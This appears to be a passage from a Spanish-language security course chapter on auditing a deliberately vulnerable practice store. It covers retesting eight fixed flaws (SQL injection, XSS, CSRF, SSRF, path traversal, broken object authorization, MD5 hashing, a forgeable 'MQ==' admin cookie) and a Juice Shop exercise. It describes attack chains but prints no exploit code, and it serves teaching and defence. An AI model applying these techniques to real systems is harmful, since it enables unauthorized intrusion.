*Diagrama: **Anatomía de un hallazgo.** Un documento con seis bloques apilados, cada uno con su pregunta. Título y severidad (¿qué falla y qué tan grave?). Descripción (¿qué ocurre?). Evidencia (¿cómo lo reproduzco?), con los pasos numerados y la línea del registro. Impacto (¿qué pierde el negocio?). Corrección (¿qué cambio la cierra?). Verificación (¿cómo compruebo que se cerró y que lo legítimo sigue funcionando?). A la izquierda, el lector que decide ve las tres primeras preguntas y el impacto; a la derecha, quien corrige usa la evidencia, la corrección y la verificación.* ([ver el diagrama](https://aaramirez.github.io/seguridad-informatica/14-proyecto-auditar-la-tienda.html#14-diagrama-5))

## Corregir, volver a probar y cerrar

La auditoría no termina con el informe, y el auditor no corrige: corrige el equipo, y el auditor **vuelve a probar**. La **reprueba** (*retest*) es la misma lista de exploits, lanzada contra la versión corregida. Un hallazgo no se cierra cuando alguien dice «ya lo arreglé», sino cuando **el exploit que lo demostró deja de funcionar y lo legítimo sigue funcionando**.

El modo `--segura` de `tienda_lab.py` es la tienda corregida. Esta es la reprueba hecha en este computador con el script de la práctica y con las pruebas de los capítulos anteriores:

| Falla | Corrección aplicada en `--segura` | Vulnerable | Con `--segura` |
|---|---|---|---|
| F1 | Consulta parametrizada; error genérico | 500 con el mensaje de SQLite; 12 hashes | 200 sin filas; ningún hash |
| F2 | Salida codificada, `Content-Security-Policy: default-src 'self'; script-src 'none'` y cookie `HttpOnly` | el `<script>` llega crudo | llega codificado (`&lt;script&gt;`) |
| F3 | Solo `POST` con token CSRF atado a la sesión | un `GET` cambia la dirección | `GET` da 404; `POST` sin token, 403 |
| F4 | Solo esquema `https` y el nombre de host exacto `imagenes.tienda.ejemplo.com` | 200 con `AKIAEJEMPLO0000FALSO` | 400 |
| F5 | Solo nombres `factura-NNNNN.txt`, con sesión iniciada y de un pedido del usuario (o admin): sin sesión o con factura ajena, 404 | 200 con `PASARELA_CLAVE=…` | 404 |
| F6 | Comprobar el dueño del pedido; 404 si no es suyo | Renata lee el 59530: 200 | 404, idéntico al de un pedido que no existe |
| F7 | PBKDF2-HMAC-SHA256 (*Password-Based Key Derivation Function 2*, una función lenta para derivar claves de contraseñas), 600.000 iteraciones y sal de 16 bytes | MD5 sin sal | `pbkdf2_sha256$600000$<sal>$<hash>` |
| F8 | Token al azar con `HttpOnly; SameSite=Strict`; bloqueo a los 5 fallos | `MQ==` abre `/admin` (200); sin bloqueo | `MQ==` da 403; el sexto intento da 429 |

En modo `--segura` la cadena principal queda rota en el primer eslabón (no salen hashes), el atajo de la cookie falsificada da 403 y las dos ramas laterales dan 400 y 404. La rama de la pasarela (F5) se cierra con dos reglas, no una: el nombre permitido y el dueño de la factura (como F6); solo con el nombre, la factura de Martina seguiría a un número de distancia de Renata. La respuesta trae además `X-Content-Type-Options: nosniff` y `X-Frame-Options: DENY`. El segundo laboratorio es la reprueba: aplica las correcciones una por una y lanza todos los exploits; mira cuáles quedan abiertos y por qué cerrar una sola no basta. Si cierras solo la F1, la cadena principal se rompe, pero el atajo de la F8 sigue dando el administrador: **cerrar la falla famosa no cerró la más grave**.

> **Laboratorio interactivo: Aplica las correcciones y vuelve a lanzar todos los exploits del curso: mira cuáles quedan abiertos**
>
> Cada casilla es la corrección de una falla. Márcalas una por una (o pulsa «Aplicar todas») y lanza los exploits: una tabla dice cuáles quedan abiertos con su puntaje, y debajo se ve el estado de cuatro caminos del atacante: la cadena principal, el atajo con la cookie falsificada, la rama de la nube y la de la pasarela. Con todo aplicado el resultado coincide con el del modo --segura. Prueba a cerrar solo la F1: la cadena se rompe, pero el atajo no.
>
> Los exploits son los de los capítulos 7 y 8, en la tienda simulada de esta página (la misma que `tienda_lab.py`). «Abierto» quiere decir que el exploit consiguió lo que busca. Cierra las fallas de a una y fíjate en que la cadena principal y el atajo se rompen en lugares distintos. Si la F1 está cerrada y la F7 no, el MD5 sigue ahí «latente»: no hay cómo sacar los hashes, pero un descuido nuevo los entregaría.
>
> Se usa en la página: https://aaramirez.github.io/seguridad-informatica/14-proyecto-auditar-la-tienda.html#14-lab-2

**Lo que «cerrado» no dice.** La reprueba solo prueba lo que se le pide, y una auditoría honesta termina con lo que **sigue pendiente**. Contra la tienda en modo `--segura`, la auditoría de este curso dejó tres observaciones, comprobadas en este computador, que no eran de las ocho:

- **Sin límite de largo en la dirección.** La prueba de abuso del [capítulo 13](https://aaramirez.github.io/seguridad-informatica/13-prompts-seguridad-produccion.html) (una dirección de 5.000 caracteres) falla en `--segura`: la F3 está cerrada, pero la tienda acepta cualquier tamaño.
- **El bloqueo es por usuario y por IP, no por IP.** Sesenta intentos fallidos repartidos en las 12 cuentas, desde una sola IP, dieron 60 respuestas 401 y ningún 429 (con la tienda recién arrancada: si antes corriste `auditoria.py`, `soporte` ya está bloqueada y devuelve 429, así que reinicia la tienda); el límite es de 5 por usuario. El relleno de credenciales de la madrugada del incidente (pares filtrados de otro sitio, uno o pocos intentos por cuenta) no lo tocaría. Hace falta la regla de detección por IP del capítulo 12, y un límite por IP.
- **Las sesiones no caducan.** El token vive en la memoria del servidor hasta que este se reinicia y la cookie no tiene `Max-Age`; y, como la tienda corre en `http://127.0.0.1`, no tiene el atributo `Secure`, recomendado en toda cookie de sesión servida por HTTPS. (El cierre de sesión sí funciona: `/salir` invalida el token en el servidor.)

Esas tres entran al informe como observaciones, con su verificación, y alimentan el **informe de cierre**: un documento corto con la tabla de la reprueba (falla, prueba, resultado antes y después), las observaciones pendientes y la fecha. En una empresa, quien aprueba el cierre es el dueño del sistema, no el auditor.

> **En la práctica.** Tres hábitos de una buena auditoría. **Uno**: cada hallazgo se escribe pensando en quien lo va a corregir; si no lo puede reproducir con la evidencia, no se corregirá. **Dos**: se prioriza con el negocio y con las cadenas, no solo con el puntaje: la falla más famosa casi nunca es la más grave. **Tres**: nada se da por cerrado sin volver a lanzar el exploit que lo demostró, y sin comprobar que lo legítimo sigue funcionando.

### Práctica (en la terminal): Auditar Juice Shop en tu computador: los retos de una y dos estrellas, con el informe de cada uno

OWASP Juice Shop es una tienda vulnerable a propósito, hecha para practicar, que corre en tu computador y no necesita registro. Los retos están clasificados de una a seis estrellas, y esta práctica usa solo los de una y dos. Cada reto resuelto es un hallazgo: lo escribes con la plantilla del capítulo. Solo se ataca tu propia copia, en `localhost`. Necesitas Node.js, en la versión que pida el README del proyecto.

Descarga la distribución empaquetada para Node.js de tu sistema desde la página de versiones, `https://github.com/juice-shop/juice-shop/releases` (el archivo se llama `juice-shop-<versión>_node24_<sistema>_<arquitectura>` y es `.zip` o `.tgz`; elige el de tu sistema y tu arquitectura, por ejemplo `x64` o `arm64`, y comprueba en el README qué versiones de Node se usan), descomprímela, entra a la carpeta y arranca:

```
cd juice-shop_<versión>
npm start
```

Reemplaza `<versión>` por la que descargaste (por ejemplo, la carpeta se llamaría `juice-shop_20.5.0`). Abre `http://localhost:3000`. Juice Shop lleva la cuenta de lo que encuentras en su **tablero de retos** (*Score Board*), y encontrar el tablero es en sí el primer reto, de una estrella: no tiene enlace visible, así que hay que buscarlo en lo que el navegador carga. Con el tablero abierto, filtra por dificultad de una y dos estrellas. Para cada reto que resuelvas, escribe un hallazgo con las seis partes: título, severidad, evidencia (los pasos), impacto, corrección y verificación. Para elegir la severidad, calcula el vector CVSS 3.1 como en la tabla del capítulo.

1. Resuelve al menos cinco retos de una y dos estrellas y escribe el hallazgo de cada uno con la plantilla.
2. Agrupa tus hallazgos por **causa raíz** (qué línea de código o decisión de diseño los produjo): validación que falta, autorización que falta, secreto expuesto, configuración por omisión, etc.
3. Para dos de ellos, escribe qué prompt le darías a un asistente para que no los vuelva a producir, con el método del capítulo 13.

**Qué observar:** los retos fáciles de Juice Shop se parecen mucho entre sí: casi todos se reducen a unas pocas raíces (una entrada que no se valida, un recurso al que no se le comprueba el dueño, algo expuesto que no debía estarlo). Si tu agrupación por causa raíz tiene menos grupos que hallazgos, eso es lo que quiere decir «las fallas famosas son pocas clases de error», la tesis de este curso: una corrección en la raíz cierra varios hallazgos a la vez.

## La idea clave

Una auditoría vale por su informe: **hallazgo, evidencia, impacto y corrección verificable**. Empieza con un papel (el alcance y las reglas de compromiso, aunque la tienda sea tuya), sigue con el reconocimiento y el modelo de amenazas, **encadena** las fallas como lo haría el atacante (F1 filtra los hashes, F7 los rompe, se entra como `admin` y se exportan los pedidos; o el atajo de F8, la cookie `MQ==`), prioriza con el puntaje y con el negocio (la falla más grave, F8 con 9,1, no es la más famosa) y termina volviendo a lanzar los mismos exploits contra la versión corregida: un hallazgo se cierra cuando el ataque deja de funcionar y lo legítimo sigue funcionando. Y se dice lo que queda pendiente: «cerrado» solo significa que *estos* exploits ya no sirven.

## Pruébate

### Pruébate

- **¿Por qué se escribe un alcance y unas reglas de compromiso aunque la tienda sea del propio auditor?**
  Respuesta: Porque es el hábito que protege en la vida real (sin autorización escrita, una prueba es un delito), porque el alcance evita que la prueba se salga de lo acordado y porque las reglas dicen qué hacer ante un dato real o una caída. Un auditor sin ese papel es indistinguible de un atacante.
- **¿Por qué F8 (9,1) es más grave que F1 (7,5), si la inyección SQL es la falla más famosa?**
  Respuesta: Porque F8 no necesita nada: con un solo `curl` y la cookie `MQ==` se obtiene el administrador, con confidencialidad e integridad altas. F1 entrega hashes que aún hay que romper. Que una falla sea famosa no dice qué tan fácil ni qué tan dañina es de explotar.
- **¿Qué enseña la cadena F1 → F7 → admin → exportar que un puntaje por falla no muestra?**
  Respuesta: Que fallas de severidad media o alta, encadenadas, dan un impacto mayor que cada una: F1 filtra los hashes y F7 los vuelve claves. Por eso se priorizan las cadenas y no solo las fallas, y cerrar un solo eslabón corta ese camino pero no los atajos.
- **Cierras solo la F1 y vuelves a lanzar los exploits. ¿Qué esperas ver?**
  Respuesta: Que la cadena principal quede rota en el primer eslabón (no salen hashes), pero que el atajo de la F8 (la cookie `MQ==`) siga dando el panel de administración y la exportación; también quedan abiertas F2 a F7. Una reprueba muestra lo que una corrección parcial deja.
- **¿Qué debe tener la verificación de un hallazgo además de que el exploit falle?**
  Respuesta: Una comprobación de que el uso legítimo sigue funcionando: una corrección que rompe el comportamiento normal no es una corrección. Por ejemplo, que Renata aún pueda ver su pedido, y no solo que no pueda ver el de Martina.

## Para investigar

### Para investigar

*Estas preguntas no se responden en el capítulo: búscalas por tu cuenta.*

1. ¿Qué son las métricas temporales y de entorno de CVSS y cómo cambiarían el puntaje de F6 para una tienda que guarda datos personales de clientes?
   Pista: busca «CVSS 3.1 environmental metrics security requirements».
2. ¿Qué es EPSS y en qué se diferencia de CVSS para decidir qué corregir primero?
   Pista: busca «EPSS FIRST exploit prediction scoring system».
3. ¿Cómo se escribe una regla de alcance cuando la prueba incluye a un proveedor en la nube, y qué políticas publican los proveedores sobre pruebas de penetración?
   Pista: busca «cloud provider penetration testing policy».
4. ¿Qué diferencia hay entre una prueba de penetración, una evaluación de vulnerabilidades y un ejercicio de *red team*?
   Pista: busca «penetration test vs vulnerability assessment vs red team».
5. ¿Cómo se pide a un equipo de *bug bounty* que informe una vulnerabilidad de forma coordinada, y qué es un archivo `security.txt`?
   Pista: busca «[RFC 9116](https://www.rfc-editor.org/rfc/rfc9116) security.txt coordinated vulnerability disclosure».

## Para saber más

### Para saber más

- [NIST SP 800-115, Technical Guide to Information Security Testing and Assessment](https://csrc.nist.gov/pubs/sp/800/115/final) · la guía de pruebas de seguridad del NIST, en inglés
- [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/) · la guía de pruebas de aplicaciones web, con un método por categoría, en inglés
- [CVSS v3.1, especificación](https://www.first.org/cvss/v3.1/specification-document) · la fórmula completa de FIRST que usa la tabla del capítulo, en inglés
- [OWASP Juice Shop, versiones](https://github.com/juice-shop/juice-shop/releases) · la tienda vulnerable de la práctica, en inglés
- [OWASP API Security Top 10](https://owasp.org/www-project-api-security/) · las clases de falla de las APIs, con la autorización por objeto a la cabeza, en inglés
- [Capítulo 13, Prompts para generar código seguro](https://aaramirez.github.io/seguridad-informatica/13-prompts-seguridad-produccion.html) · cómo pedirle a un asistente el código que cierra estas fallas
